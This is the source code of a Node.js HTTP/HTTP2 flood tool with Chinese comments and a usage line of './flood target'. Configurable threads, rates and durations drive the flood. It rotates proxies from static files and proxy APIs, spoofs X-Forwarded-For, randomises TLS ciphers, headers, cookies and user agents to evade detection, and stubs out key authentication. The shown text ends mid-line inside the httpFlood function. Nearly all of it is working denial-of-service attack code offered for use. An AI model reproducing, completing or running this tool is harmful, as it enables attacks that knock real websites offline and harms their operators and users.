const v8 = require('v8');
const vm = require('vm');
const fs = require('fs');
const path = require('path');
const process = require('process');
const { exec } = require('child_process');
let axios;
try {
  // 先尝试原始路径
  axios = require('axios/dist/node/axios.cjs');
} catch (e1) {
  try {
    // pkg环境下可能的路径
    const axiosPath = path.join(__dirname, '../node_modules/axios/dist/node/axios.cjs');
    axios = require(axiosPath);
  } catch (e2) {
    try {
      // 最后回退到标准require
      axios = require('axios');
    } catch (e3) {
      console.log('❌ 无法加载axios模块');
      process.exit(1);
    }
  }
}
const crypto = require('crypto');
const { program } = require('commander');
const tls = require('tls');
const http = require('http');
const http2 = require('http2');
const cluster = require('cluster');
const UAParser = require('ua-parser-js');

// 设置进程最大监听器数量
process.setMaxListeners(0);
require('events').EventEmitter.defaultMaxListeners = 0;

// 错误处理
process.on('uncaughtException', () => {});
process.on('unhandledRejection', () => {});
process.on('warning', () => {});

// 启用垃圾回收
if (!global.gc) {
  v8.setFlagsFromString('--expose-gc');
  global.gc = vm.runInNewContext('gc');
}

// 命令行参数解析器
class Parser {
  constructor(argv) {
    program
      .option('-r, --rate <number>', '每秒请求', 100)
      .option('-t, --thread <number>', '线程数量', 30)
      .option('-s, --second <number>', '持续时间', 3600)
      .option('-k, --key <string>', '启动密钥', 'bypass')
      .option('-c, --cookie <string>', '请求CK', 'random')
      .option('-d, --postData <string>', '请求数据', 'none')
      .option('-v, --version <string>', '请求协议', 'http2')
      .option('-p, --proxy <string>', '代理文件', 'proxy.txt')
      .option('-u, --userAgent <string>', '用户代理', 'windows')
      .option('-m, --minutes <string>', '代理轮询间隔(支持s/m/h单位)', '0')
      .option('--api <string>', '代理API文件', 'api.txt')
      .option('-H, --headers <string>', '自定义标头(JSON或base64)', 'none')
      .option('--debug <number>', '调试模式 (1=开启)', 0);
    
    program.allowExcessArguments(true);
    program.parse(argv);
    this.args = program.opts();
  }
  
  getHelp() {
    console.log('Usage: ./flood target [options]');
    console.log('Options:');
    console.log('  -t int    | 线程数量 默认: 30');
    console.log('  -r int    | 每秒请求 默认: 100');
    console.log('  -s int    | 持续时间 默认: 3600');
    console.log('  -d string | 请求数据 默认: none (支持[a5][s6][rand/8]占位符)');
    console.log('  -v string | 请求协议 默认: http2');
    console.log('  -u string | 用户代理 默认: windows');
    console.log('  -p string | 代理文件 默认: proxy.txt (使用"none"跳过)');
    console.log('  -m string | 代理轮询间隔 默认: 0 (关闭)');
    console.log('            | 支持格式: 10s(秒) 5m(分钟) 1h(小时) 或纯数字(分钟)');
    console.log('  --api string | 代理API文件 默认: api.txt');
    console.log('  -H string | 自定义标头 默认: none');
    console.log('            | 格式: JSON {"key":"value"} 或 b64:base64编码');
    console.log('  --debug 1 | 调试模式(隐藏) 默认: 0 (关闭)');
    console.log('');
    console.log('代理模式说明:');
    console.log('  -p proxy.txt          | 仅使用静态代理');
    console.log('  -m 5 --api api.txt    | 智能API模式，每5分钟轮换(自动识别)');
    console.log('  -p proxy.txt -m 5 --api api.txt | 混合模式，先用静态后轮换');
    console.log('');
    console.log('占位符说明:');
    console.log('  [a5]  = 5位随机字母 (A-Z,a-z)');
    console.log('  [s6]  = 6位随机数字 (0-9)');
    console.log('  [rand/8] = 8位随机字符 (字母+数字)');
    console.log('  URL路径支持: /api/test/[rand/8]');
    console.log('');
    console.log('自定义标头示例:');
    console.log('  -H \'{"a_ip":"xxx","a_time":"123"}\'  | JSON格式');
    console.log('  -H "b64:eyJhX2lwIjoieHh4In0="       | Base64格式');
    console.log('nqb001-v2.6版本');
  }
}

// 工具函数：判断是否是JSON
function isJson(str) {
  return str.startsWith('{') && str.endsWith('}');
}

// 主程序开始
const parser = new Parser(process.argv);

// 如果参数不足，显示帮助并退出
if (process.argv.length < 3) {
  parser.getHelp();
  process.exit(1);
}

// 解析URL和命令行参数
const targetUrl = process.argv[2];
const url = new URL(targetUrl);
const rate = parser.args.rate;
const thread = parser.args.thread;
const duration = parser.args.second;
// 清理参数中的嵌套引号
const cleanParam = (param) => {
  if (!param || typeof param !== 'string') return param;
  // 去除首尾的单引号或双引号
  let cleaned = param;
  while ((cleaned.startsWith("'") && cleaned.endsWith("'")) ||
         (cleaned.startsWith('"') && cleaned.endsWith('"'))) {
    cleaned = cleaned.slice(1, -1);
  }
  return cleaned;
};

const cookie = cleanParam(parser.args.cookie);
const postData = parser.args.postData;
const userAgent = cleanParam(parser.args.userAgent);
const version = parser.args.version;
const customHeadersInput = parser.args.headers;
const debugMode = parseInt(parser.args.debug) === 1;

// 统计数据存储
let stats = {};
let rateInterval = 0;

// 根据请求速率设置间隔
if (rate < 100) {
  rateInterval = 1;
}

// 确定请求方法和内容类型
let method = 'GET';
let contentType = undefined;
if (postData !== 'none') {
  method = 'POST';
  if (isJson(postData)) {
    contentType = 'application/json; charset=UTF-8';
  } else {
    contentType = 'application/x-www-form-urlencoded; charset=UTF-8';
  }
}

// 时间格式解析函数
function parseTimeToMinutes(timeStr) {
  if (!timeStr) return 0;
  
  const str = timeStr.toString().toLowerCase();
  
  // 如果是纯数字，默认为分钟
  if (/^\d+$/.test(str)) {
    return parseInt(str);
  }
  
  // 解析带单位的时间
  const match = str.match(/^(\d+)(s|m|h)?$/);
  if (!match) {
    console.log(`[ERROR] 无效的时间格式: ${timeStr}`);
    return 0;
  }
  
  const value = parseInt(match[1]);
  const unit = match[2] || 'm'; // 默认单位为分钟
  
  switch (unit) {
    case 's': return value / 60;      // 秒转分钟
    case 'm': return value;            // 分钟
    case 'h': return value * 60;       // 小时转分钟
    default: return value;             // 默认分钟
  }
}

// 解析自定义标头的函数
function parseCustomHeaders(input) {
  if (!input || input === 'none') {
    return {};
  }
  
  // 检测是否是base64编码
  if (input.startsWith('b64:')) {
    try {
      const decoded = Buffer.from(input.slice(4), 'base64').toString('utf-8');
      return JSON.parse(decoded);
    } catch (e) {
      console.log('[WARN] Base64解码或JSON解析失败，忽略自定义标头');
      return {};
    }
  }
  
  // 尝试JSON解析
  try {
    const headers = JSON.parse(input);
    // 自动去除值两端的单引号或双引号（可能有多层）
    const cleanHeaders = {};
    for (const [key, value] of Object.entries(headers)) {
      if (typeof value === 'string') {
        // 去除首尾的单引号或双引号，处理多层嵌套
        let cleanValue = value;
        // 持续去除首尾引号，直到没有为止
        while ((cleanValue.startsWith("'") && cleanValue.endsWith("'")) ||
               (cleanValue.startsWith('"') && cleanValue.endsWith('"'))) {
          cleanValue = cleanValue.slice(1, -1);
        }
        cleanHeaders[key] = cleanValue;
      } else {
        cleanHeaders[key] = value;
      }
    }
    return cleanHeaders;
  } catch (e) {
    // JSON解析失败，尝试简单键值对格式 key:value;key2:value2
    try {
      const headers = {};
      input.split(';').forEach(pair => {
        const colonIndex = pair.indexOf(':');
        if (colonIndex > 0) {
          const key = pair.substring(0, colonIndex).trim();
          const value = pair.substring(colonIndex + 1).trim();
          if (key) {
            headers[key] = value;
          }
        }
      });
      return headers;
    } catch (e2) {
      console.log('[WARN] 标头解析失败，忽略自定义标头');
      return {};
    }
  }
}

// 解析命令行中的自定义标头
const customHeaders = parseCustomHeaders(customHeadersInput);
// 调试：打印解析后的headers
if (debugMode && Object.keys(customHeaders).length > 0) {
  console.log('🔧 解析后的自定义headers:', JSON.stringify(customHeaders, null, 2));
}

// 自定义标头信息输出
if (Object.keys(customHeaders).length > 0) {
  console.log(`[INFO] 自定义标头已加载: ${Object.keys(customHeaders).length}个`);
}

// 调试模式提示
if (debugMode && cluster.isWorker) {
  console.log('[INFO] 🔍 调试模式已启用，随机采样显示请求/响应详情');
}

// 调试工具函数 - 配对模式
let debugPairs = new Map(); // 存储调试配对信息

function createDebugPair() {
  // 创建调试配对：100%显示调试信息
  if (!debugMode) return null;
  const debugId = Date.now().toString(36) + Math.random().toString(36).substr(2);
  // 存储配对信息
  debugPairs.set(debugId, { timestamp: Date.now() });
  return debugId;
}

function debugRequest(protocol, cookieValue, customHeaders, allHeaders = {}, debugId = null) {
  if (!debugId) return null;
  
  console.log(`\n🔍 [${protocol.toUpperCase()} DEBUG ${debugId}] 发送请求:`);
  console.log(`Cookie: ${cookieValue}`);
  
  // 显示完整请求头
  if (Object.keys(allHeaders).length > 0) {
    console.log('完整请求头:', JSON.stringify(allHeaders, null, 2));
  }
  
  if (Object.keys(customHeaders).length > 0) {
    console.log('自定义标头:', JSON.stringify(customHeaders, null, 2));
  }
  
  // 存储配对信息
  debugPairs.set(debugId, { protocol, timestamp: Date.now() });
  return debugId;
}

function debugResponse(protocol, statusCode, headers, body, debugId = null) {
  if (!debugId || !debugPairs.has(debugId)) return;
  
  const pairInfo = debugPairs.get(debugId);
  console.log(`\n📥 [${protocol.toUpperCase()} DEBUG ${debugId}] 收到响应:`);
  console.log(`状态码: ${statusCode}`);
  
  // 显示完整响应标头
  const headerObj = typeof headers === 'string' ? parseHttpHeaders(headers) : headers;
  if (Object.keys(headerObj).length > 0) {
    console.log('完整响应标头:', JSON.stringify(headerObj, null, 2));
  }
  
  if (body && body.length > 0) {
    let displayBody = body;
    
    // 检查是否需要解压gzip
    const contentEncoding = headerObj['content-encoding'] || headerObj['Content-Encoding'];
    if (contentEncoding && contentEncoding.toLowerCase().includes('gzip')) {
      console.log('🔧 检测到gzip压缩');
      console.log('💡 要查看内容，可以用: -H \'{"Accept-Encoding":"identity"}\'');
    }
    
    console.log('响应内容:', displayBody);
  }
  
  // 清理配对信息
  debugPairs.delete(debugId);
  console.log('---');
}

// 解析HTTP标头字符串为对象
function parseHttpHeaders(headerString) {
  const headers = {};
  headerString.split('\r\n').forEach(line => {
    const colonIndex = line.indexOf(':');
    if (colonIndex > 0) {
      const key = line.substring(0, colonIndex).trim().toLowerCase();
      const value = line.substring(colonIndex + 1).trim();
      headers[key] = value;
    }
  });
  return headers;
}

// 代理轮询管理类
class ProxyRotator {
  constructor(staticProxyFile, apiFile, intervalMinutes) {
    this.staticProxyFile = staticProxyFile;
    this.apiFile = apiFile;
    this.intervalMinutes = intervalMinutes;
    this.apiUrls = [];
    this.currentProxies = [];
    this.rotationTimer = null;
    
    // 加载静态代理
    this.loadStaticProxies();
    
    // 如果启用轮询，加载API地址
    if (this.intervalMinutes > 0) {
      this.loadApiUrls();
      // 注意：startRotation现在需要在外部调用，因为它是异步的
    }
  }
  
  loadStaticProxies() {
    // 如果没有指定代理文件或文件名为"none"，跳过加载
    if (!this.staticProxyFile || this.staticProxyFile === 'none') {
      if (this.intervalMinutes > 0) {
        console.log('[INFO] - 纯API模式：仅使用API代理轮换');
      } else {
        console.log('[INFO] - 跳过静态代理加载');
      }
      return;
    }
    
    if (!this.staticProxyFile.endsWith('.txt')) {
      this.currentProxies.push(this.staticProxyFile);
    } else {
      try {
        const proxyFile = fs.readFileSync(this.staticProxyFile, 'utf-8');
        const proxyText = proxyFile.toString();
        const lines = proxyText.replace('\r', '').split('\n');
        this.currentProxies = lines.filter(line => line.trim() !== '');
        console.log(`[INFO] - 加载静态代理: ${this.currentProxies.length}个`);
      } catch (error) {
        // 如果启用了API轮换，静态代理文件不存在不是致命错误
        if (this.intervalMinutes > 0 && fs.existsSync(this.apiFile)) {
          console.log(`[WARN] - 静态代理文件不存在，将使用API代理`);
          this.currentProxies = [];
        } else {
          console.log(`[ERROR] - 代理文件读取失败: ${error.message}`);
          process.exit(1);
        }
      }
    }
  }
  
  loadApiUrls() {
    try {
      if (fs.existsSync(this.apiFile)) {
        const apiFile = fs.readFileSync(this.apiFile, 'utf-8');
        const apiText = apiFile.toString();
        const lines = apiText.replace('\r', '').split('\n');
        this.apiUrls = lines.filter(line => line.trim() !== '');
      }
    } catch (error) {
      console.log(`API文件读取失败: ${error.message}`);
    }
  }
  
  
  async refreshProxies() {
    if (this.apiUrls.length === 0) return;
    
    console.log('[INFO] - 开始轮换代理');
    
    const newProxies = [];
    const apiStatus = {};
    let validApiCount = 0;
    
    for (let i = 0; i < this.apiUrls.length; i++) {
      const apiUrl = this.apiUrls[i];
      const apiName = `api_${i + 1}`;
      
      try {
        const response = await axios.get(apiUrl, { timeout: 10000 });
        const data = response.data;
        
        if (typeof data === 'string') {
          const lines = data.replace('\r', '').split('\n');
          const validProxies = lines.filter(line => line.trim() !== '' && line.includes(':'));
          
          if (validProxies.length > 0) {
            newProxies.push(...validProxies);
            apiStatus[apiName] = 200;
            validApiCount++;
          } else {
            apiStatus[apiName] = 'empty';
          }
        } else {
          apiStatus[apiName] = 'invalid_format';
        }
      } catch (error) {
        if (error.response) {
          apiStatus[apiName] = error.response.status;
        } else if (error.code === 'ECONNABORTED') {
          apiStatus[apiName] = 'timeout';
        } else {
          apiStatus[apiName] = 'error';
        }
      }
    }
    
    // 打印API状态
    console.log('[INFO] - 代理轮换完成');
    console.log(JSON.stringify(apiStatus, null, 2));
    
    if (newProxies.length > 0) {
      // 只使用最新的API代理，完全替换
      const uniqueProxies = [...new Set(newProxies)];
      const previousCount = this.currentProxies.length;
      this.currentProxies = uniqueProxies;
      
      // 打印统计信息
      console.log(`[INFO] - 有效接口数: ${validApiCount} | 成功获取代理数: ${newProxies.length} | 代理IP唯一数: ${uniqueProxies.length}`);
      
      if (previousCount > 0) {
        console.log(`[INFO] - 已替换之前的${previousCount}个代理`);
      }
    } else {
      console.log('[WARN] - 未能获取到任何有效代理');
      
      // API失败时的降级策略
      if (this.currentProxies.length > 0) {
        console.log(`[INFO] - API获取失败，继续使用当前${this.currentProxies.length}个代理`);
      } else {
        console.log('[ERROR] - 无可用代理，请检查API或提供静态代理文件');
      }
    }
  }
  
  async startRotation() {
    if (this.intervalMinutes <= 0 || this.apiUrls.length === 0) return;
    
    // 显示轮换间隔信息
    const intervalStr = this.intervalMinutes < 1 ? 
      `${Math.round(this.intervalMinutes * 60)}秒` : 
      `${this.intervalMinutes}分钟`;
    
    // 如果没有静态代理或者静态代理为空，立即从API获取
    if (this.currentProxies.length === 0) {
      console.log('[INFO] - 无静态代理，立即从API获取');
      await this.refreshProxies(); // 重要：添加await等待完成
    } else {
      console.log(`[INFO] - 使用静态代理启动，${intervalStr}后开始轮换`);
    }
    
    // 设置定时轮换
    this.rotationTimer = setInterval(async () => {
      await this.refreshProxies();
    }, this.intervalMinutes * 60 * 1000);
  }
  
  getRandomProxy() {
    if (this.currentProxies.length === 0) return null;
    return this.currentProxies[Math.floor(Math.random() * this.currentProxies.length)];
  }
  
  getProxyCount() {
    return this.currentProxies.length;
  }
  
  stop() {
    if (this.rotationTimer) {
      clearInterval(this.rotationTimer);
      this.rotationTimer = null;
    }
  }
}

// 代理管理器变量（主进程初始化，子进程为null）
let proxyRotator = null;
let proxyList = [];

// TLS相关配置
const curves = [
  'X25519', 'P-256', 'P-384', 'P-521',
  'ffdhe2048', 'ffdhe3072', 'ffdhe4096', 'ffdhe6144', 'ffdhe8192'
];

const signatureAlgorithms = [
  'ecdsa_secp256r1_sha256', 'ecdsa_secp384r1_sha384', 'ecdsa_secp521r1_sha512',
  'rsa_pss_rsae_sha256', 'rsa_pss_rsae_sha384', 'rsa_pss_rsae_sha512',
  'rsa_pss_pss_sha256', 'rsa_pss_pss_sha384', 'rsa_pss_pss_sha512',
  'ed25519', 'ed448', 'rsa_pkcs1_sha256', 'rsa_pkcs1_sha384', 'rsa_pkcs1_sha512'
];

const ciphers = [
  'TLS_AES_256_GCM_SHA384', 'TLS_CHACHA20_POLY1305_SHA256', 'TLS_AES_128_GCM_SHA256',
  'TLS_AES_128_CCM_SHA256', 'TLS_AES_128_CCM_8_SHA256', 'ECDHE-ECDSA-AES256-GCM-SHA384',
  'ECDHE-RSA-AES256-GCM-SHA384', 'DHE-RSA-AES256-GCM-SHA384', 'ECDHE-ECDSA-CHACHA20-POLY1305',
  'ECDHE-RSA-CHACHA20-POLY1305', 'DHE-RSA-CHACHA20-POLY1305', 'ECDHE-ECDSA-AES128-GCM-SHA256',
  'ECDHE-RSA-AES128-GCM-SHA256', 'DHE-RSA-AES128-GCM-SHA256', 'ECDHE-ECDSA-AES256-SHA384',
  'ECDHE-RSA-AES256-SHA384', 'DHE-RSA-AES256-SHA256', 'ECDHE-ECDSA-AES128-SHA256',
  'ECDHE-RSA-AES128-SHA256', 'DHE-RSA-AES128-SHA256', 'RSA-PSK-AES256-GCM-SHA384',
  'DHE-PSK-AES256-GCM-SHA384', 'RSA-PSK-CHACHA20-POLY1305', 'DHE-PSK-CHACHA20-POLY1305',
  'ECDHE-PSK-CHACHA20-POLY1305', 'AES256-GCM-SHA384', 'PSK-AES256-GCM-SHA384',
  'PSK-CHACHA20-POLY1305', 'RSA-PSK-AES128-GCM-SHA256', 'DHE-PSK-AES128-GCM-SHA256',
  'AES128-GCM-SHA256', 'PSK-AES128-GCM-SHA256', 'AES256-SHA256', 'AES128-SHA256',
  '!aNULL', '!eNULL'
];

const ecdhCurve = curves.join(':');
const sigalgs = signatureAlgorithms.join(':');
const cipherList = ciphers.join(':');

// HTTP请求相关配置
const fetchSites = ['none', 'same-site', 'same-origin', 'cross-site'];
const fetchModes = ['navigate', 'same-origin', 'no-cors', 'cors', 'websocket', 'nested-navigate'];
const fetchDests = [
  'xslt', 'font', 'video', 'frame', 'style', 'audio', 'track', 'image',
  'embed', 'empty', 'worker', 'iframe', 'report', 'script', 'object',
  'document', 'manifest', 'paintworklet', 'sharedworker', 'serviceworker', 'audioworklet'
];
const languages = [
  'aa', 'ab', 'ae', 'af', 'ak', 'am', 'an', 'ar', 'as', 'av', 'ay', 'az', 'ba', 'be',
  'bg', 'bh', 'bi', 'bm', 'bn', 'bo', 'br', 'bs', 'ca', 'ce', 'ch', 'co', 'cr', 'cs',
  'cu', 'cv', 'cy', 'da', 'de', 'dv', 'dz', 'ee', 'el', 'en', 'eo', 'es', 'et', 'eu',
  'fa', 'ff', 'fi', 'fj', 'fo', 'fr', 'fy', 'ga', 'gd', 'gl', 'gn', 'gu', 'gv', 'ha',
  'he', 'hi', 'ho', 'hr', 'ht', 'hu', 'hy', 'hz', 'ia', 'id', 'ie', 'ig', 'ii', 'ik',
  'io', 'is', 'it', 'iu', 'ja', 'jv', 'ka', 'kg', 'ki', 'kj', 'kk', 'kl', 'km', 'kn',
  'ko', 'kr', 'ks', 'ku', 'kv', 'kw', 'ky', 'la', 'lb', 'lg', 'li', 'ln', 'lo', 'lt',
  'lu', 'lv', 'mg', 'mh', 'mi', 'mk', 'ml', 'mn', 'mr', 'ms', 'mt', 'my', 'na', 'nb',
  'nd', 'ne', 'ng', 'nl', 'nn', 'no', 'nr', 'nv', 'ny', 'oc', 'oj', 'om', 'or', 'os',
  'pa', 'pi', 'pl', 'ps', 'pt', 'qu', 'rm', 'rn', 'ro', 'ru', 'rw', 'sa', 'sc', 'sd',
  'se', 'sg', 'si', 'sk', 'sl', 'sm', 'sn', 'so', 'sq', 'sr', 'ss', 'st', 'su', 'sv',
  'sw', 'ta', 'te', 'tg', 'th', 'ti', 'tk', 'tl', 'tn', 'to', 'tr', 'ts', 'tt', 'tw',
  'ty', 'ug', 'uk', 'ur', 'uz', 've', 'vi', 'vo', 'wa', 'wo', 'xh', 'yi', 'yo', 'za',
  'zh', 'zu'
];

// 身份验证类 (đã bypass)
class Authenticate {
  async verify(key) {
    return true; // bypass
  }
}

// 配置HTTP2参数
let http2Settings = {};
const initialHttp2Settings = {
  headerTableSize: 65536,
  initialWindowSize: 6291456,
  maxHeaderListSize: 262144,
  enablePush: false
};

const alternateHttp2Settings = {
  headerTableSize: 65536,
  initialWindowSize: 131072,
  maxFrameSize: 16384,
  enablePush: false
};

// 交替HTTP2设置的函数
let useInitialSettings = true;
function setupHttp2Settings() {
  http2Settings = initialHttp2Settings;
  setInterval(() => {
    if (useInitialSettings) {
      http2Settings = alternateHttp2Settings;
    } else {
      http2Settings = initialHttp2Settings;
    }
    useInitialSettings = !useInitialSettings;
  }, 20000);
}

// 工具函数
function spoof() {
  return Array.from({ length: 4 }, () => Math.floor(Math.random() * 256)).join('.');
}

function getRandomInt(min, max) {
  return Math.floor(Math.random() * (max - min + 1) + min);
}

function getRandomElement(array) {
  return array[Math.floor(Math.random() * array.length)];
}

function getRandomString(length) {
  let result = '';
  const characters = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789';
  const charactersLength = characters.length;
  for (let i = 0; i < length; i++) {
    result += characters.charAt(Math.floor(Math.random() * charactersLength));
  }
  return result;
}

// 生成随机字母
function getRandomAlpha(length) {
  let result = '';
  const letters = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz';
  for (let i = 0; i < length; i++) {
    result += letters.charAt(Math.floor(Math.random() * letters.length));
  }
  return result;
}

// 生成随机数字
function getRandomDigits(length) {
  let result = '';
  const digits = '0123456789';
  for (let i = 0; i < length; i++) {
    result += digits.charAt(Math.floor(Math.random() * digits.length));
  }
  return result;
}

// 处理POST数据占位符
function processPostData(template) {
  if (typeof template !== 'string' || template === 'none') {
    return template;
  }
  
  let processedData = template;
  
  // 处理[a数字]占位符 - 随机字母
  processedData = processedData.replace(/\[a(\d+)\]/g, (match, length) => {
    return getRandomAlpha(parseInt(length));
  });
  
  // 处理[s数字]占位符 - 随机数字
  processedData = processedData.replace(/\[s(\d+)\]/g, (match, length) => {
    return getRandomDigits(parseInt(length));
  });
  
  // 处理[rand/数字]占位符 - 使用原有getRandomString函数
  processedData = processedData.replace(/\[rand\/(\d+)\]/g, (match, length) => {
    return getRandomString(parseInt(length));
  });
  
  return processedData;
}

function getUa() {
  const templates = {
    windows: "Mozila/5.0 (Windows NT 10.0; Win64; x64) Apple WebKit/537.36 (KHTML, like Gecko) Chrme {version}.0.0.0",
    android: "Mozilla/5.0 (Linux; Android 12; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{version}.0.0.0",
    ios: "Mozilla/5.0 (iPhone; CPU iPhone OS 16_3 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) CriOS/{version}.0.0.0 Mobile/15E148 Safari/604.1",
    weixin: "Mozilla/5.0 (Linux; Android 12; V2188A Build/SP1A.210812.003; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/{version}.0.0.0 XWEB/4309 MMWEBSDK/20220805 Mobile Safari/537.36 MMWEBID/823 MicroMessenger/8.0.27.2220(0x28001B3F) WeChat/arm64 Weixin NetType/WIFI Language/zh_CN ABI/arm64"
  };
  
  const template = templates[userAgent] || userAgent;
  const version = String(getRandomInt(127, 131));
  return template.replace('{version}', version);
}

function getPath() {
  return (url.pathname + url.search).replace(/\[rand\/(\d+)\]/, (match, length) => {
    return getRandomString(parseInt(length));
  });
}

function getPayload() {
  let payload = `${method} ${getPath()} HTTP/1.1\r\n`;

  // 如果有自定义头部，HTTPS模式下完全覆盖
  const hasCustomHeaders = Object.keys(customHeaders).length > 0;
  const isHttpsMode = url.protocol === 'https:';

  if (hasCustomHeaders && isHttpsMode) {
    // HTTPS + 自定义头部 = 完全覆盖模式

    // Host是必须的
    payload += `Host: ${url.host}\r\n`;

    // 添加所有自定义头部
    for (const [key, value] of Object.entries(customHeaders)) {
      const lowerKey = key.toLowerCase();
      // 跳过Host（已经添加）
      if (lowerKey === 'host') continue;

      // 如果是User-Agent且有-u参数，使用-u参数
      if (lowerKey === 'user-agent' && userAgent) {
        payload += `User-Agent: ${getUa()}\r\n`;
        continue;
      }

      payload += `${key}: ${value}\r\n`;
    }

    // 如果自定义头部没有User-Agent，但有-u参数，添加UA
    if (!customHeaders['User-Agent'] && !customHeaders['user-agent'] && userAgent) {
      payload += `User-Agent: ${getUa()}\r\n`;
    }

    // 如果自定义头部没有Cookie，但有-c参数，添加Cookie
    if (!customHeaders['Cookie'] && !customHeaders['cookie'] && cookie !== 'none') {
      let cookieValue;
      if (cookie === "random") {
        const cookieName = getRandomString(getRandomInt(8, 16));
        const cookieVal = getRandomString(getRandomInt(16, 32));
        cookieValue = `${cookieName}=${cookieVal}`;
      } else {
        cookieValue = cookie;
      }
      payload += `Cookie: ${cookieValue}\r\n`;
    }

  } else {
    // 默认模式：HTTP模式 或 HTTPS无自定义头部
    const userAgentStr = getUa();
    const parser = new UAParser(userAgentStr);
    const result = parser.getResult();

    payload += "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7\r\n";
    payload += "Accept-Encoding: gzip, deflate, br\r\n";
    payload += `Accept-Language:${getRandomElement(languages)}\r\n`;
    payload += "Cache-Control: no-cache\r\n";
    payload += `Host:${url.host}\r\n`;
    payload += "Pragma: no-cache\r\n";
    payload += `Sec-Fetch-Dest:${getRandomElement(fetchDests)}\r\n`;
    payload += `Sec-Fetch-Mode:${getRandomElement(fetchModes)}\r\n`;
    payload += `Sec-Fetch-Site:${getRandomElement(fetchSites)}\r\n`;
    payload += "Sec-Fetch-User: ?1\r\n";
    payload += "Upgrade-Insecure-Requests: 1\r\n";
    payload += `User-Agent:${userAgentStr}\r\n`;

    // 处理Cookie
    let cookieValue;
    if (cookie === "random") {
      const cookieName = getRandomString(getRandomInt(8, 16));
      const cookieVal = getRandomString(getRandomInt(16, 32));
      cookieValue = `${cookieName}=${cookieVal}`;
    } else {
      cookieValue = cookie;
    }
    payload += `Cookie:${cookieValue}\r\n`;

    // 添加浏览器相关头信息
    const browserName = result.browser.name || "Chrome";
    const browserMajor = result.browser.major || "128";
    const randomVersion = getRandomInt(24, 99);
    payload += `Sec-Ch-Ua: "${browserName}";v="${browserMajor}", "Chromium";v="${browserMajor}", "Not-A.Brand";v="${randomVersion}"\r\n`;
    payload += "Sec-Ch-Ua-Mobile: ?0\r\n";
    payload += `Sec-Ch-Ua-Platform: "${result.os.name || "Windows"}"\r\n`;
    payload += `X-Forwarded-For:${spoof()}\r\n`;

    // HTTP模式下，自定义标头是增强模式（添加而非覆盖）
    if (!isHttpsMode && hasCustomHeaders) {
      for (const [key, value] of Object.entries(customHeaders)) {
        const lowerKey = key.toLowerCase();
        if (lowerKey === 'host' || lowerKey === 'content-length') {
          continue;
        }
        payload += `${key}: ${value}\r\n`;
      }
    }
  }
  
  // 如果是POST请求，添加相关头信息和数据
  if (method === "POST") {
    const processedPostData = processPostData(postData);
    payload += `Content-Type:${contentType}\r\n`;
    payload += `Content-Length:${Buffer.byteLength(processedPostData)}\r\n\r\n`;
    payload += processedPostData;
  } else {
    payload += "\r\n";
  }
  
  return payload;
}

function getHeaders() {
  const userAgentStr = getUa();
  const parser = new UAParser(userAgentStr);
  const result = parser.getResult();
  
  const headers = {
    ':method': method,
    ':path': getPath(),
    ':authority': url.host,
    ':scheme': 'https',
    'x-wc-nmlb': spoof(),
    'accept': `text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7;x=${getRandomString(5)}`,
    'accept-language': getRandomElement(languages),
    'sec-ch-ua-mobile': result.os.name === 'Android' ? '?1' : '?0',
    'sec-ch-ua-platform': `"${result.os.name || "Windows"}"`,
    'sec-fetch-dest': getRandomElement(fetchDests),
    'sec-fetch-mode': getRandomElement(fetchModes),
    'sec-fetch-site': getRandomElement(fetchSites),
    'sec-fetch-user': '?1',
    'upgrade-insecure-requests': '1',
    'cookie': cookie === 'random' ? 
      `${getRandomString(getRandomInt(8, 16))}=${getRandomString(getRandomInt(16, 32))}` : 
      cookie,
    'user-agent': userAgentStr
  };
  
  // 添加自定义标头（HTTP/2不允许修改伪标头）
  for (const [key, value] of Object.entries(customHeaders)) {
    const lowerKey = key.toLowerCase();
    // 跳过伪标头（以:开头）和一些核心标头
    if (key.startsWith(':') || lowerKey === 'host' || lowerKey === 'content-length') {
      continue;
    }
    // 使用小写键名以符合HTTP/2规范
    headers[lowerKey] = value;
  }
  
  // 如果是POST请求，添加相关头信息
  if (method === 'POST') {
    const processedPostData = processPostData(postData);
    headers['content-type'] = contentType;
    headers['content-length'] = Buffer.byteLength(processedPostData);
  }
  
  return headers;
}

function getRandomHeader() {
  const headers = getHeaders();
  
  // 添加一些随机的额外头信息
  const extraHeaders = {
    'priority': 'u=0, i',
    'sec-gpc': '1',
    'te': 'trailers',
    'pragma': 'no-cache',
    'cache-control': 'no-cache',
    'x-forwarded-proto': 'https',
    'x-requested-with': 'XMLHttpRequest',
    'sec-ch-ua-platform-version': '15.0.0',
    'sec-ch-ua-model': '""',
    'sec-ch-ua-arch': 'x86',
    'sec-ch-ua-bitness': '64',
    'sec-ch-ua-full-version': '128.0.6167.189',
    'sec-ch-ua-full-version-list': 'Not A(Brand";v="99.0.0.0", "Google Chrome";v="128.0.6167.189", "Chromium";v="128.0.6167.189'
  };
  
  const extraHeaderKeys = Object.keys(extraHeaders);
  
  // 添加3-13个随机的额外头信息
  for (let i = 0; i < getRandomInt(3, 13); i++) {
    let key = getRandomElement(extraHeaderKeys);
    // 确保不会覆盖已有的头信息
    while (key in headers) {
      key = getRandomElement(extraHeaderKeys);
    }
    headers[key] = extraHeaders[key];
  }
  
  return headers;
}

// HTTP洪水攻击
function httpFlood() {
  setInterval(() => {
    // 子进程从proxyList获取代理
    if (proxyList.length === 0) return;
    const proxy = proxyList[Math.floor(Math.random() * proxyList.length)];
    if (!proxy) return;
    const proxyParts = proxy.split(':');
    
    // 解析代理认证 (支持 host:port:user:pass 格式)
    const proxyHost = proxyParts[0];
    const proxyPort = proxyParts[1];
    const proxyUser = proxyParts[2] || null;
    const proxyPass = proxyParts[3] || null;
    
    const connectHeaders = {};
    if (proxyUser && proxyPass) {
      const credentials = Buffer.from(`${proxyUser}:${proxyPass}`).toString('base64');
      connectHeaders['Proxy-Authorization'] = `Basic ${credentials}`;
    }
    
    // 设置代理选项
    const options = {
      host: proxyHost,
      port: proxyPort,
      method: 'CONNECT',
      path: url.hostname + (url.port === '' ? 
